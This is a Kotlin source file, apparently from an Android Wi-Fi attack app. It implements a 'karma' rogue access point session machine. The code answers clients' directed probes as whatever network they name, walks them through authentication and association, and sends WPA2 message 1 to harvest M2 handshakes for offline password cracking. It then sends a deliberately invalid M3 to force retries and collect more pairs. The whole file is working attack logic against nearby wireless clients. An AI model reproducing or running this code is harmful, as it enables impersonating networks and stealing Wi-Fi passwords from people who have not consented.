package com.whyfi.app.usbmon

import java.security.SecureRandom

/**
 * 🧲 The karma session machine (plan Task 2,
 * docs/superpowers/specs/2026-12-31-karma-attack-design.md): pure logic
 * over [KarmaFrames]. Events in (what the air gave us), response frames
 * out (what [whyfiusb.cpp]'s karmaSend transmits AND records). One arm,
 * many concurrent client sessions — each with its own ANonce, 802.11
 * sequence counter and replay counter, so any-probe mode's interleaved
 * clients never cross-feed (a mixed-up ANonce means an uncrackable pair).
 *
 * The catch is the client's M2: its MIC is keyed by the real PSK (the
 * SSID matches, so the PMK matches). The zeroed-MIC M3 we answer makes
 * the client drop off and retry — each retry another pair for the 🔑.
 */
class Karma(
    private val ourMac: ByteArray,
    /** null = any-probe mode: answer every directed probe. */
    val targetedSsid: String?,
    /** RSN IEs observed per SSID (the clone); unknown SSIDs get the
     *  default WPA2-PSK/CCMP suite. */
    private val observedRsns: Map<String, ByteArray> = emptyMap(),
) {
    sealed class In {
        /** A directed probe request naming [ssid] (blank = broadcast —
         *  nothing to claim, no answer). */
        class Probe(val client: String, val ssid: String) : In()
        class Auth(val client: String) : In()

        /** The association request's SSID IE names the network the client
         *  believes it is joining — the authoritative salt binding. */
        class Assoc(val client: String, val ssid: String? = null) : In()
        class EapolM2(val client: String) : In()
    }

    private class Session(
        val mac: ByteArray,
        var ssid: String?,
        val anonce: ByteArray,
        var seq: Int = 0,          // 802.11 seq ctl — increments per SENT frame
        var replay: Long = 0,      // EAPOL replay counter — increments per M1
        var authed: Boolean = false,
        var assoced: Boolean = false,
    )

    private val sessions = LinkedHashMap<String, Session>()
    private val rand = SecureRandom()

    /** Completed crackable pairs (one per client M2). */
    var caughtPairs = 0
        private set

    /** Clients that handed us at least one M2. */
    val clients: Set<String> get() = caughtMacs
    private val caughtMacs = LinkedHashSet<String>()

    private fun newSession(client: String, ssid: String?): Session {
        val anonce = ByteArray(32).also { rand.nextBytes(it) }
        val s = Session(macBytes(client), ssid, anonce)
        sessions[client] = s
        return s
    }

    /** The SSID a caught pair belongs to — the lucky shot's PBKDF2 salt. */
    fun ssidOf(client: String): String? = sessions[client]?.ssid ?: caughtSsids[client]
    private val caughtSsids = HashMap<String, String>()

    private fun rsnFor(ssid: String?): ByteArray =
        ssid?.let { observedRsns[it] } ?: KarmaFrames.rsnPskIe()

    /** Feed one observed event; returns the frames to transmit (and record). */
    fun on(event: In): List<ByteArray> {
        return when (event) {
        is In.Probe -> {
            if (event.ssid.isBlank()) return emptyList()
            // Over-length SSIDs from malformed probes must not crash the
            // driver (security review): refuse, do not throw.
            val ssidBytes = event.ssid.toByteArray()
            if (ssidBytes.size > 32) return emptyList()
            if (targetedSsid != null && event.ssid != targetedSsid) return emptyList()
            val s = sessions[event.client] ?: newSession(event.client, event.ssid)
            // Once the exchange has bound a salt (assoc), later probes for
            // other SSIDs must not rewrite it (evidence integrity).
            if (!s.assoced) s.ssid = event.ssid
            listOf(KarmaFrames.probeResp(ourMac, s.mac, event.ssid, rsnFor(event.ssid), ++s.seq))
        }
        is In.Auth -> {
            val s = sessions[event.client] ?: return emptyList() // never probed for us
            if (s.assoced) {
                // Retry after our garbage M3: a fresh session (new ANonce),
                // the count survives.
                val old = s
                val fresh = newSession(event.client, old.ssid)
                fresh.authed = true
                return listOf(KarmaFrames.authResp(ourMac, fresh.mac, ++fresh.seq))
            }
            s.authed = true
            listOf(KarmaFrames.authResp(ourMac, s.mac, ++s.seq))
        }
        is In.Assoc -> {
            val s = sessions[event.client] ?: return emptyList()
            if (!s.authed) return emptyList()
            // The assoc request's own SSID IE is the authoritative salt —
            // but only a well-formed one, only until the first bind (a
            // later or injected assoc must not rewrite it, security
            // review), and in targeted mode only the network we lure as.
            val assocSsid = event.ssid?.takeIf {
                it.isNotEmpty() && it.toByteArray().size <= 32
            }
            if (!s.assoced && assocSsid != null && (targetedSsid == null || assocSsid == targetedSsid)) {
                s.ssid = assocSsid
            }
            s.assoced = true
            s.replay++
            listOf(
                KarmaFrames.assocResp(ourMac, s.mac, ++aid, ++s.seq),
                KarmaFrames.m1(ourMac, s.mac, s.anonce, s.replay, ++s.seq),
            )
        }
        is In.EapolM2 -> {
            val s = sessions[event.client] ?: return emptyList()
            if (!s.assoced) return emptyList()
            caughtPairs++
            caughtMacs.add(event.client)
            s.ssid?.let { caughtSsids[event.client] = it }
            s.replay++
            listOf(KarmaFrames.m3(ourMac, s.mac, s.anonce, s.replay, ++s.seq))
        }
        }
    }

    /** The next association ID (0 is never granted — M4, final review). */
    private var aid = 0

    private fun macBytes(mac: String): ByteArray =
        mac.split(':').map { it.toInt(16).toByte() }.toByteArray()
}
